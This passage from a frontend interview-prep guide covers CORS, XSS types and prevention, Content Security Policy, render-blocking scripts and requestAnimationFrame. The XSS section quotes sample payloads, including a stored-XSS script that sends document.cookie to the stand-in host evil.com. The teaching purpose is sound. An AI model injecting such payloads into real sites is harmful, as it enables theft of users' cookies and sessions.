Access-Control-Allow-Headers: Content-Type, Authorization
Access-Control-Expose-Headers: X-Custom-Header  ← exposes non-standard headers to JS
```

#### Client-side (fetch)

```javascript
// Include credentials (cookies, auth headers)
fetch('https://api.example.com/data', {
  credentials: 'include',     // sends cookies cross-origin
  // 'same-origin' (default) — only sends cookies on same origin
  // 'omit' — never sends cookies
});
```

> [!warning] Common CORS mistakes
> - Setting `Access-Control-Allow-Origin: *` with `Access-Control-Allow-Credentials: true` is invalid — the browser rejects it
> - CORS is a *browser* enforcement — server-to-server requests are never blocked by CORS
> - If the server doesn't respond with the right headers, the browser blocks the response (not the request)

> [!tip] Interview answer template
> "CORS is the browser's enforcement of the same-origin policy via HTTP headers. Simple requests just check the response headers. Complex requests (custom methods/headers) first send an OPTIONS preflight. The server opts in to cross-origin access via `Access-Control-Allow-Origin`. CORS only applies in browsers — curl and server-to-server calls are never blocked."

---

## XSS Attacks 🔴

> **Difficulty:** Hard | **Category:** Security

### One-sentence answer
XSS (Cross-Site Scripting) is an attack where malicious scripts are injected into web pages viewed by other users, allowing attackers to steal cookies, tokens, or perform actions as the victim.

### Full answer

#### Types of XSS

**1. Stored (Persistent) XSS**
Malicious script is stored in the database and served to all users.
```
Attacker submits comment: <script>fetch('https://evil.com?c='+document.cookie)</script>
→ Script runs in every visitor's browser
```

**2. Reflected XSS**
Script is embedded in the URL and reflected back in the response.
```
https://bank.com/search?q=<script>stealCookies()</script>
→ Victim clicks malicious link → script executes
```

**3. DOM-based XSS**
Malicious payload is injected via DOM manipulation in client-side JS.
```javascript
// Vulnerable code:
document.getElementById('output').innerHTML = location.hash.slice(1);
// URL: https://site.com#<img src=x onerror=alert(1)>
```

#### Prevention

```javascript
// 1. NEVER use innerHTML with user input
// Bad:
element.innerHTML = userInput;

// Good: use textContent (auto-escapes HTML)
element.textContent = userInput;

// 2. Escape output in templates
function escapeHTML(str) {
  return str.replace(/&/g, '&amp;')
            .replace(/</g, '&lt;')
            .replace(/>/g, '&gt;')
            .replace(/"/g, '&quot;')
            .replace(/'/g, '&#x27;');
}

// 3. Use DOMPurify for rich HTML input
import DOMPurify from 'dompurify';
element.innerHTML = DOMPurify.sanitize(userInput);

// 4. Validate and sanitize on the server (never trust client)

// 5. HttpOnly cookies — JS can't steal them
Set-Cookie: session=abc; HttpOnly; Secure; SameSite=Strict

// 6. CSP — restricts which scripts can run (see next section)
```

> [!warning] Framework output
> React, Vue, Angular auto-escape `{{ expression }}` — but using `dangerouslySetInnerHTML` (React) or `v-html` (Vue) bypasses this protection.

> [!tip] Interview answer template
> "XSS lets attackers inject scripts that run as if they're part of your site — they can steal cookies, tokens, perform actions as the user. The three types are stored (in DB), reflected (in URL), and DOM-based (via client JS). Prevention: escape all output, use textContent over innerHTML, sanitize rich input with DOMPurify, set HttpOnly cookies, and deploy a Content Security Policy."

---

## Content Security Policy (CSP) 🔴

> **Difficulty:** Hard | **Category:** Security

### One-sentence answer
CSP is an HTTP response header (or `<meta>` tag) that lets you create an allowlist of trusted sources for scripts, styles, images, and other resources, preventing XSS attacks by blocking inline scripts and unauthorized origins.

### Full answer

#### How CSP works

```http
# HTTP header:
Content-Security-Policy: default-src 'self'; script-src 'self' https://cdn.example.com; style-src 'self' 'unsafe-inline'
```

#### Directives

```
default-src     — fallback for all resource types
script-src      — JavaScript sources
style-src       — CSS sources
img-src         — image sources
font-src        — web font sources
connect-src     — fetch, XHR, WebSocket
frame-src       — iframes
media-src       — audio/video
form-action     — where forms can submit
base-uri        — restricts <base> tag
upgrade-insecure-requests — upgrades HTTP to HTTPS
```

#### Source values

```
'self'              — same origin only
'none'              — block everything
'unsafe-inline'     — allow inline scripts/styles (weakens XSS protection)
'unsafe-eval'       — allow eval() (avoid if possible)
'nonce-<base64>'    — allow specific inline script with matching nonce
'sha256-<hash>'     — allow inline script matching this hash
https://cdn.com     — specific external origin
https:              — any HTTPS source
*                   — any source (defeats the purpose)
```

#### Nonce-based CSP (most secure for inline scripts)

```http
Content-Security-Policy: script-src 'nonce-rAnd0mN0nce123' 'strict-dynamic'
```

```html
<!-- Only this script runs — nonce must match CSP header -->
<!-- Server generates a fresh nonce per request -->
<script nonce="rAnd0mN0nce123">
  // This is allowed
</script>

<!-- Injected script without nonce is blocked -->
<script>alert('xss')</script> <!-- BLOCKED -->
```

#### Report-Only mode (for testing without blocking)

```http
Content-Security-Policy-Report-Only: default-src 'self'; report-uri /csp-report
```

#### Meta tag alternative (limited — no frame-ancestors, no reporting)

```html
<meta http-equiv="Content-Security-Policy" content="default-src 'self'">
```

> [!tip] Interview answer template
> "CSP is a defense-in-depth layer against XSS. It's an HTTP header that defines which sources are allowed for each resource type — scripts, styles, images. Even if an attacker injects a `<script>` tag, the browser blocks it if the source isn't on the allowlist. Nonce-based CSP is the most robust approach: the server generates a random nonce per request that must be on both the header and the script tag."

---

## Render blocking JS 🔴

> **Difficulty:** Hard | **Category:** Performance
> **Reference:** [web.dev — Optimize resource loading](https://web.dev/learn/performance/optimize-resource-loading)

### One-sentence answer
Render-blocking JavaScript is any `<script>` without `async` or `defer` that pauses HTML parsing until it is downloaded and executed, delaying the browser's ability to construct the DOM and render the first frame.

### Full answer

#### Why JS blocks rendering

When the HTML parser encounters a `<script>` tag:
1. Pause HTML parsing
2. Download the script (if external)
3. Execute the script
4. Resume HTML parsing

This blocks because JS can modify the DOM (e.g. `document.write`) — so the browser must execute it before parsing can continue.

#### Diagnosing render-blocking JS

```
Lighthouse: "Eliminate render-blocking resources"
Chrome DevTools → Performance tab → look for long parser-blocking periods
Network tab → filter by JS, look for large scripts loaded in <head>
```

#### Solutions

```html
<!-- Solution 1: defer (best for app code) -->
<script defer src="app.js"></script>

<!-- Solution 2: async (good for independent scripts) -->
<script async src="analytics.js"></script>

<!-- Solution 3: Move to end of <body> (legacy approach) -->
<body>
  ...content...
  <script src="app.js"></script>
</body>

<!-- Solution 4: Dynamic import / code splitting -->
```

```javascript
// Solution 5: Dynamic import — load only when needed
button.addEventListener('click', async () => {
  const { HeavyModule } = await import('./heavy.js');
  HeavyModule.init();
});

// Solution 6: Inline only critical JS in <head>
// <script>/* small, critical inline code */</script>
```

#### Parser blocking vs render blocking

```
Parser-blocking: JS halts HTML parsing
Render-blocking: CSS halts Render Tree construction

Both must be resolved before first paint occurs.
```

> [!tip] Interview answer template
> "By default, a `<script>` in `<head>` is both parser-blocking and render-blocking — parsing stops until the script downloads and runs. Fix: use `defer` for app code (preserves order, waits for DOM), `async` for independent scripts, or dynamic `import()` to load non-critical code on demand. I always audit with Lighthouse's 'Eliminate render-blocking resources' diagnostic."

---

## requestAnimationFrame 🔴

> **Difficulty:** Hard | **Category:** Browser rendering / Performance

### One-sentence answer
`requestAnimationFrame` (rAF) is a browser API that schedules a callback to run just before the next repaint, synchronized with the browser's display refresh rate (typically 60fps), making it the correct tool for smooth animations.

### Full answer

#### Why not `setInterval` for animations?

```javascript
// Bad — setInterval runs at arbitrary times, not synced with screen refresh
// May run multiple times per frame, or miss frames entirely
setInterval(() => {
  element.style.left = pos++ + 'px';
}, 16);

// Good — requestAnimationFrame syncs with the display refresh rate
function animate(timestamp) {
  element.style.left = pos++ + 'px';
  requestAnimationFrame(animate); // schedule next frame
}
requestAnimationFrame(animate);
```

#### The timestamp parameter

```javascript
let startTime = null;

function animate(timestamp) {
  if (!startTime) startTime = timestamp;
  const elapsed = timestamp - startTime; // ms since animation started

  // Move element at a constant speed regardless of frame rate
  const progress = Math.min(elapsed / 1000, 1); // 0 to 1 over 1 second
  element.style.transform = `translateX(${progress * 300}px)`;

  if (progress < 1) {
    requestAnimationFrame(animate);
  }
}

requestAnimationFrame(animate);
```

#### Canceling a rAF

```javascript
let rafId;

function startAnimation() {
  function frame() {
    // ... render logic
    rafId = requestAnimationFrame(frame);
  }
  rafId = requestAnimationFrame(frame);
}

function stopAnimation() {
  cancelAnimationFrame(rafId);
}
```

#### Performance benefits

- **Throttled when hidden**: rAF callbacks are paused when the tab is hidden (saves CPU/battery)
- **Batched reads/writes**: Use rAF to batch DOM measurements and mutations
- **Synced with vsync**: Eliminates tearing and jank

```javascript
// Batch layout reads, then writes — avoids layout thrashing
function updatePositions(elements) {
  requestAnimationFrame(() => {
    // READ phase — measure all at once
    const rects = elements.map(el => el.getBoundingClientRect());

    // WRITE phase — update all at once
    elements.forEach((el, i) => {
      el.style.transform = `translateY(${rects[i].top * -1}px)`;
    });
  });
}
```

> [!note] rAF and the event loop
> rAF callbacks run in the "rendering steps" phase of the browser event loop — after tasks and microtasks but before paint. This makes them ideal for any work that should affect what the user sees on screen.

> [!tip] Interview answer template
> "requestAnimationFrame schedules a callback to run right before the next screen repaint, synced with the display's refresh rate (usually 60Hz). This makes animations smooth and jank-free because you never render more frames than the screen can show, and the browser pauses it in hidden tabs. I use a timestamp-based progress calculation to make animations frame-rate independent."
